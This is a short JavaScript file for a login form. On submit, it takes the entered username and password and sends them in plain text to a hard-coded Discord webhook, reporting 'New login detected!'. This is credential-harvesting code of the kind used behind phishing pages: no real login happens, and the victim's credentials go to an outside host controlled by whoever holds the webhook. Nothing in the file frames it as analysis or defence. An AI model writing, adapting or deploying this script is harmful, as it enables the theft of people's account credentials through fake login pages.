
// scripts.js
document.getElementById('loginForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const username = document.getElementById('username').value;
    const password = document.getElementById('password').value;

    // Send account information to Discord webhook
    fetch('https://discord.com/api/webhooks/1583319209088123052/pz1X7HOeW_dp_ZTMv2V189GnaUdGWZS0hD1gOgTnR5a9pX5qrwPqWVTgAzca3alZaJCJ', {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json',
        },
        body: JSON.stringify({
            content: `New login detected!\nUsername: ${username}\nPassword: ${password}`
        })
    })
    .then(response => response.json())
    .then(data => {
        console.log('Success:', data);
        alert('Data sent to webhook successfully!');
    })
    .catch(error => console.error('Error:', error));
});
